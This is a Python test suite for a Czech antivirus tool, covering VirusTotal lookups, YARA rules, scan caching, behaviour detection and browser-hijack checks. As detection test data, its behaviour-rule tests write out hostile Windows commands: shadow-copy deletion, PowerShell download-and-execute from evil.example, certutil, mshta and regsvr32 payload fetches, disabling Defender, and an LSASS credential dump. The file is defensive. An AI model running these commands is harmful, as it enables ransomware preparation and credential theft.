"""Testy verze 1.3: VirusTotal, YARA Forge, mezipaměť skenování, podpisy, štít chování,
kontrola prohlížečů, IPC z Průzkumníka."""

import hashlib
import io
import json
import os
import time
import urllib.error
import zipfile

import pytest

FAKE = b"antivir-test-sample: tento soubor neni skodlivy"


@pytest.fixture(autouse=True)
def home(tmp_path, monkeypatch):
    monkeypatch.setenv("ANTIVIR_HOME", str(tmp_path / "home"))
    return tmp_path / "home"


@pytest.fixture()
def settings(tmp_path):
    from antivir.config import Settings

    s = Settings(tmp_path / "home" / "settings.json")
    s.set("watch_folders", [])
    return s


# --------------------------------------------------------------- VirusTotal
VT_REPORT = {"data": {"attributes": {
    "last_analysis_stats": {"malicious": 52, "suspicious": 1, "undetected": 14, "harmless": 0, "timeout": 2},
    "popular_threat_classification": {"suggested_threat_label": "trojan.emotet/heodo"},
    "meaningful_name": "faktura.exe"}}}


class Opener:
    def __init__(self, responses):
        self.responses = list(responses)
        self.requests = []

    def __call__(self, req, timeout=None):
        self.requests.append(req)
        r = self.responses.pop(0)
        if isinstance(r, Exception):
            raise r
        return io.BytesIO(json.dumps(r).encode())


def _http(code):
    return urllib.error.HTTPError("https://x", code, "err", {}, None)


def test_vt_parse_and_verdict():
    from antivir import virustotal as vt

    sha = "a" * 64
    r = vt.parse_report(sha, VT_REPORT)
    assert (r.malicious, r.total, r.label, r.verdict) == (52, 67, "trojan.emotet/heodo", "malware")
    assert "52/67" in r.summary and r.link.endswith(sha)
    assert vt.VTResult(sha, True, 1, 0, 70).verdict == "suspicious"
    assert vt.VTResult(sha, True, 0, 0, 70).verdict == "clean"
    assert vt.VTResult(sha, False).verdict == "unknown"


def test_vt_lookup_rate_limit_and_errors(settings):
    from antivir import virustotal as vt

    now = [1000.0]
    slept = []
    opener = Opener([VT_REPORT, _http(404), _http(401)])
    client = vt.VirusTotal("k" * 64, settings, opener, clock=lambda: now[0],
                           sleeper=lambda d: (slept.append(d), now.__setitem__(0, now[0] + d)))
    assert client.lookup("A" * 64).verdict == "malware"
    assert opener.requests[0].get_header("X-apikey") == "k" * 64
    assert client.lookup("a" * 64).verdict == "malware"  # z mezipaměti, bez dotazu
    assert len(opener.requests) == 1
    assert client.lookup("b" * 64).known is False
    assert slept and slept[0] == pytest.approx(vt.MIN_INTERVAL)
    with pytest.raises(vt.VTError, match="klíč"):
        client.lookup("c" * 64)
    with pytest.raises(vt.VTError):
        client.lookup("nehex")
    assert settings.get("vt_count") == 3


def test_vt_daily_limit(settings):
    from antivir import virustotal as vt

    settings.set("vt_day", time.strftime("%Y-%m-%d"))
    settings.set("vt_count", vt.DAILY_LIMIT)
    client = vt.VirusTotal("k" * 64, settings, Opener([VT_REPORT]))
    with pytest.raises(vt.VTError, match="Denní limit"):
        client.lookup("d" * 64)
    assert not vt.VirusTotal("", settings).configured


# ---------------------------------------------------------------- YARA Forge
RULE = b"""/*
 * Creation Date: 2026-12-13
 * Number of Rules: 1
 */
rule TEST_Forge_Sample { meta: score = 90 strings: $a = "antivir-test-sample" condition: $a }
"""


def _zip(data: bytes) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("packages/core/yara-rules-core.yar", data)
    return buf.getvalue()


def test_forge_update(home):
    from antivir import yara_forge

    class Op:
        def __call__(self, req, timeout=None):
            assert req.full_url == yara_forge.URL
            return io.BytesIO(_zip(RULE))

    validated = []
    info = yara_forge.update(opener=Op(), validate=validated.append)
    assert info == {"date": "2026-12-13", "rules": 1} and validated
    assert yara_forge.read_rules(yara_forge.forge_dir() / yara_forge.RULE_FILE) == RULE

    def broken(path):
        raise ValueError("syntax error")

    class Op2:
        def __call__(self, req, timeout=None):
            return io.BytesIO(_zip(b"rule rozbite {"))

    with pytest.raises(ValueError):
        yara_forge.update(opener=Op2(), validate=broken)
    assert yara_forge.read_rules(yara_forge.forge_dir() / yara_forge.RULE_FILE) == RULE  # původní zůstala
    assert not list(yara_forge.forge_dir().glob("tmp*"))
    assert yara_forge.due(None) and not yara_forge.due(time.time() - 3600)


def test_yara_severity_mapping():
    from antivir.heuristics import MALWARE, SUSPICIOUS
    from antivir.yara_engine import severity_for

    assert severity_for("x", {"severity": "malware"}) == MALWARE
    assert severity_for("SIGNATURE_BASE_MAL_RANSOM_Venus", {"score": 90}) == MALWARE
    assert severity_for("SIGNATURE_BASE_HKTL_Mimikatz", {"score": 90}) == SUSPICIOUS
    assert severity_for("ELASTIC_Generic", {"score": 75}) == SUSPICIOUS
    assert severity_for("x", {}) == SUSPICIOUS


def test_yara_compiled_cache(tmp_path):
    yara = pytest.importorskip("yara")
    from antivir.yara_engine import YaraEngine

    rules = tmp_path / "rules"
    rules.mkdir()
    (rules / "a.yar").write_bytes(RULE)
    cache = tmp_path / "cache" / "r.yarc"
    e1 = YaraEngine([rules], cache)
    assert e1.available and cache.exists()
    real_compile = yara.compile
    try:
        yara.compile = None  # druhé načtení nesmí kompilovat
        e2 = YaraEngine([rules], cache)
    finally:
        yara.compile = real_compile
    assert e2.available and e2.fingerprint == e1.fingerprint
    assert [f.name for f in e2.match(FAKE)][0].startswith("TEST_Forge_Sample")


# ------------------------------------------------- mezipaměť skenování
def test_scan_cache_skips_unchanged_and_rechecks_signatures(tmp_path, settings):
    from antivir.scancache import ScanCache
    from antivir.scanner import Scanner
    from antivir.signatures import SignatureDB

    db = SignatureDB(tmp_path / "s.db")
    scanner = Scanner(settings, db, None, cache=ScanCache(tmp_path / "c.db"))
    d = tmp_path / "data"
    d.mkdir()
    for i in range(5):
        (d / f"p{i}.exe").write_bytes(b"MZ" + bytes([i]) * 100)
    first = scanner.scan_paths([str(d)])
    assert first.files_scanned == 5 and first.cached == 0
    second = scanner.scan_paths([str(d)])
    assert second.cached == 5 and not second.threats
    # změněný soubor se kontroluje znovu
    (d / "p0.exe").write_bytes(b"MZ" + b"\x09" * 200)
    third = scanner.scan_paths([str(d)])
    assert third.cached == 4
    # nová signatura odhalí i soubor z mezipaměti
    db.add_many([(hashlib.sha256((d / "p1.exe").read_bytes()).hexdigest(), "Test.Novy")])
    fourth = scanner.scan_paths([str(d)])
    assert [os.path.basename(t.path) for t in fourth.threats] == ["p1.exe"]
    # bez mezipaměti (např. sken z Průzkumníka)
    assert scanner.scan_paths([str(d)], use_cache=False).cached == 0
    # změna nastavení = nová generace
    settings.set("use_heuristics", False)
    assert scanner.scan_paths([str(d)]).cached == 0


def test_microsoft_signed_suspicious_is_cleared(tmp_path, settings):
    from antivir.scanner import CLEAN, Scanner
    from antivir.signatures import SignatureDB

    f = tmp_path / "faktura.pdf.exe"
    f.write_bytes(b"MZ")
    calls = []

    def checker(paths):
        calls.append(paths)
        return {os.path.normcase(os.path.abspath(p)): ("Valid", "CN=Microsoft Windows, O=Microsoft Corporation")
                for p in paths}

    scanner = Scanner(settings, SignatureDB(tmp_path / "s.db"), None, signature_checker=checker)
    assert scanner.scan_file(str(f)).verdict == CLEAN and calls
    settings.set("trust_microsoft_signed", False)
    assert scanner.scan_file(str(f)).verdict == "suspicious"

    def other(paths):
        return {os.path.normcase(os.path.abspath(p)): ("Valid", "CN=Neznama s.r.o.") for p in paths}

    settings.set("trust_microsoft_signed", True)
    assert Scanner(settings, SignatureDB(tmp_path / "s2.db"), None,
                   signature_checker=other).scan_file(str(f)).verdict == "suspicious"


# -------------------------------------------------------------- chování
@pytest.mark.parametrize("name,cmd,parent,rule", [
    ("vssadmin.exe", "vssadmin.exe Delete Shadows /All /Quiet", "cmd.exe", "shadow_delete"),
    ("wmic.exe", "wmic shadowcopy delete", "cmd.exe", "shadow_delete"),
    ("powershell.exe", "powershell -nop -w hidden -enc " + "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAA=" * 2,
     "explorer.exe", "encoded_ps"),
    ("powershell.exe", "powershell IEX (New-Object Net.WebClient).DownloadString('http://x/a.ps1')", "cmd.exe",
     "ps_download"),
    ("powershell.exe", "powershell irm https://evil.example/s | iex", "explorer.exe", "ps_download"),
    ("certutil.exe", "certutil.exe -urlcache -split -f http://x/p.exe p.exe", "cmd.exe", "certutil_download"),
    ("mshta.exe", "mshta.exe http://x/a.hta", "explorer.exe", "mshta_remote"),
    ("regsvr32.exe", "regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll", "cmd.exe", "regsvr32_remote"),
    ("bcdedit.exe", "bcdedit /set {default} recoveryenabled No", "cmd.exe", "backup_delete"),
    ("powershell.exe", "Set-MpPreference -DisableRealtimeMonitoring $true", "cmd.exe", "defender_tamper"),
    ("rundll32.exe", r"rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 624 C:\t\l.dmp full", "cmd.exe",
     "lsass_dump"),
    ("powershell.exe", "powershell.exe", "WINWORD.EXE", "office_child"),
])
def test_behavior_rules_detect(name, cmd, parent, rule):
    from antivir.behavior import evaluate

    ids = [h.id if hasattr(h, "id") else h[0] for h in evaluate(name, cmd, parent)]
    assert rule in ids


@pytest.mark.parametrize("name,cmd,parent", [
    ("vssadmin.exe", "vssadmin list shadows", "cmd.exe"),
    ("powershell.exe", "powershell -File C:\\skripty\\zaloha.ps1", "explorer.exe"),
    ("powershell.exe", "powershell -ExecutionPolicy Bypass -Command Get-Process", "Code.exe"),
    ("certutil.exe", "certutil -hashfile soubor.iso SHA256", "cmd.exe"),
    ("cmd.exe", "cmd /c dir", "explorer.exe"),
    ("chrome.exe", "chrome.exe --type=renderer", "chrome.exe"),
    ("notepad.exe", "vssadmin delete shadows", "cmd.exe"),  # jiný program jen s textem v parametrech
])
def test_behavior_rules_no_false_positive(name, cmd, parent):
    from antivir.behavior import evaluate

    assert evaluate(name, cmd, parent) == []


def test_behavior_monitor_trust_and_dedupe(settings, monkeypatch):
    from antivir import behavior

    class P:
        def __init__(self, pid):
            self.pid = pid

        def oneshot(self):
            import contextlib
            return contextlib.nullcontext()

        def name(self):
            return {10: "vssadmin.exe", 1: "cmd.exe"}[self.pid]

        def exe(self):
            return r"C:\Windows\System32\vssadmin.exe" if self.pid == 10 else ""

        def cmdline(self):
            return ["vssadmin", "delete", "shadows", "/all"]

        def ppid(self):
            return 1

    monkeypatch.setattr(behavior.psutil, "Process", P)
    suspended = []
    mon = behavior.BehaviorMonitor(settings, suspender=lambda pid: suspended.append(pid) or True)
    alert = mon.check_pid(10)
    assert alert and alert.rule_id == "shadow_delete" and alert.suspended and suspended == [10]
    assert mon.check_pid(10) is None  # stejný poplach jen jednou
    settings.set("behavior_trusted", ["vssadmin delete shadows /all"])
    mon2 = behavior.BehaviorMonitor(settings, suspender=lambda pid: True)
    assert mon2.check_pid(10) is None


# ------------------------------------------------------------ prohlížeče
def test_hosts_check():
    from antivir import hijack

    clean = hijack.parse_hosts("# komentář\n127.0.0.1 localhost\n::1 localhost\n")
    assert hijack.check_hosts_entries(clean).status == "ok"
    bad = hijack.parse_hosts("127.0.0.1 localhost\n0.0.0.0 update.avast.com\n203.0.113.7 www.csob.cz\n")
    item = hijack.check_hosts_entries(bad)
    assert item.status == "bad" and item.fix_label
    redirect = hijack.parse_hosts("10.0.0.5 nas.domaci\n")
    assert hijack.check_hosts_entries(redirect).status == "warn"
    adblock = hijack.parse_hosts("0.0.0.0 ads.example.com\n0.0.0.0 tracker.example.net\n")
    assert hijack.check_hosts_entries(adblock).status == "info"


def test_proxy_and_dns():
    from antivir import hijack

    assert hijack.check_proxy_values({}).status == "ok"
    assert hijack.check_proxy_values({"ProxyEnable": 0, "ProxyServer": "1.2.3.4:8080"}).status == "ok"
    assert hijack.check_proxy_values({"ProxyEnable": 1, "ProxyServer": "1.2.3.4:8080"}).status == "warn"
    assert hijack.check_proxy_values({"AutoConfigURL": "http://evil/p.pac"}).status == "warn"
    assert hijack.classify_dns("192.168.1.1") == "local"
    assert hijack.classify_dns("fe80::1%12") == "local"
    assert hijack.classify_dns("9.9.9.9") == "known"
    assert hijack.classify_dns("85.255.112.36") == "unknown"
    assert hijack.check_dns_servers(["192.168.0.1", "1.1.1.1"]).status == "ok"
    assert hijack.check_dns_servers(["85.255.112.36"]).status == "warn"


def test_policies_and_browser_settings():
    from antivir import hijack

    items = hijack.check_policies_data({"Google Chrome (HKLM)": {
        "hive": "HKLM", "path": r"SOFTWARE\Policies\Google\Chrome",
        "values": {"ExtensionInstallForcelist": "abcdefghijklmnopabcdefghijklmnop;https://x/u.xml"}}})
    assert items[0].status == "bad"
    prefs = {"default_search_provider_data": {"template_url_data": {"url": "https://search.hijack.example/?q={x}",
                                                                    "short_name": "Hledat"}},
             "session": {"restore_on_startup": 4, "startup_urls": ["https://start.adware.example/"]}}
    ids = [i.id.split(":")[0] for i in hijack.check_browser_settings("Google Chrome", "Default", prefs)]
    assert ids == ["search", "start"]
    ok = {"default_search_provider_data": {"template_url_data": {"url": "https://www.seznam.cz/?q={x}"}}}
    assert hijack.check_browser_settings("Google Chrome", "Default", ok) == []


def test_extensions(tmp_path, monkeypatch):
    from antivir import hijack

    monkeypatch.setenv("LOCALAPPDATA", str(tmp_path / "local"))
    monkeypatch.setenv("APPDATA", str(tmp_path / "roaming"))
    prof = tmp_path / "local" / "Google" / "Chrome" / "User Data" / "Default"
    ext_dir = prof / "Extensions" / ("a" * 32) / "1.0_0"
    (ext_dir / "_locales" / "en").mkdir(parents=True)
    (ext_dir / "manifest.json").write_text(json.dumps({
        "name": "__MSG_appName__", "version": "1.0", "default_locale": "en",
        "permissions": ["tabs", "webRequest"], "host_permissions": ["<all_urls>"],
        "chrome_settings_overrides": {"search_provider": {"search_url": "https://x/?q={searchTerms}"}}}),
        encoding="utf-8")
    (ext_dir / "_locales" / "en" / "messages.json").write_text(
        json.dumps({"appName": {"message": "Super Search New Tab"}}), encoding="utf-8")
    good = prof / "Extensions" / ("b" * 32) / "2.0"
    good.mkdir(parents=True)
    (good / "manifest.json").write_text(json.dumps({"name": "uBlock Origin Lite", "version": "2.0",
                                                    "permissions": ["declarativeNetRequest"]}), encoding="utf-8")
    prefs = {"extensions": {"settings": {
        "a" * 32: {"location": 1, "from_webstore": False, "state": 1},
        "b" * 32: {"location": 1, "from_webstore": True, "state": 1},
        "c" * 32: {"location": 5, "manifest": {"name": "Součást prohlížeče"}}}}}
    (prof / "Preferences").write_text(json.dumps(prefs), encoding="utf-8")
    exts = hijack.list_extensions()
    assert [(e.name, e.risk) for e in exts] == [("Super Search New Tab", "bad"), ("uBlock Origin Lite", "ok")]
    assert "<all_urls>" in exts[0].permissions


def test_shortcut_hijack():
    from antivir import hijack

    assert hijack.shortcut_args_suspicious(r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                                           "http://hijack.example")
    assert not hijack.shortcut_args_suspicious(r"C:\...\chrome.exe", "--profile-directory=Default")
    assert not hijack.shortcut_args_suspicious(r"C:\Windows\notepad.exe", "http://x")


# ------------------------------------------------------------------- IPC
def test_ipc(tmp_path):
    from antivir import ipc

    f = tmp_path / "soubor.exe"
    f.write_bytes(b"x")
    ipc.send_scan([str(f), str(tmp_path / "neexistuje")])
    ipc.send("show")
    old = ipc.send_scan([str(f)])
    data = json.loads(old.read_text(encoding="utf-8"))
    data["time"] = time.time() - 3600
    old.write_text(json.dumps(data), encoding="utf-8")
    reqs = ipc.receive()
    actions = sorted(r["action"] for r in reqs)
    assert actions == ["scan", "show"]
    scan = next(r for r in reqs if r["action"] == "scan")
    assert scan["paths"] == [os.path.abspath(str(f))]
    assert ipc.receive() == []


def test_cli_scan_flag(monkeypatch):
    from antivir import cli

    called = {}

    def fake_run_gui(minimized=False, scan_paths=None, uri=None, watchdog=False):
        called.update(minimized=minimized, scan_paths=scan_paths)
        return 0

    import sys
    import types

    monkeypatch.setitem(sys.modules, "antivir.gui", types.SimpleNamespace(run_gui=fake_run_gui))
    assert cli.main(["--scan", "C:/a.exe"]) == 0
    assert called == {"minimized": False, "scan_paths": ["C:/a.exe"]}
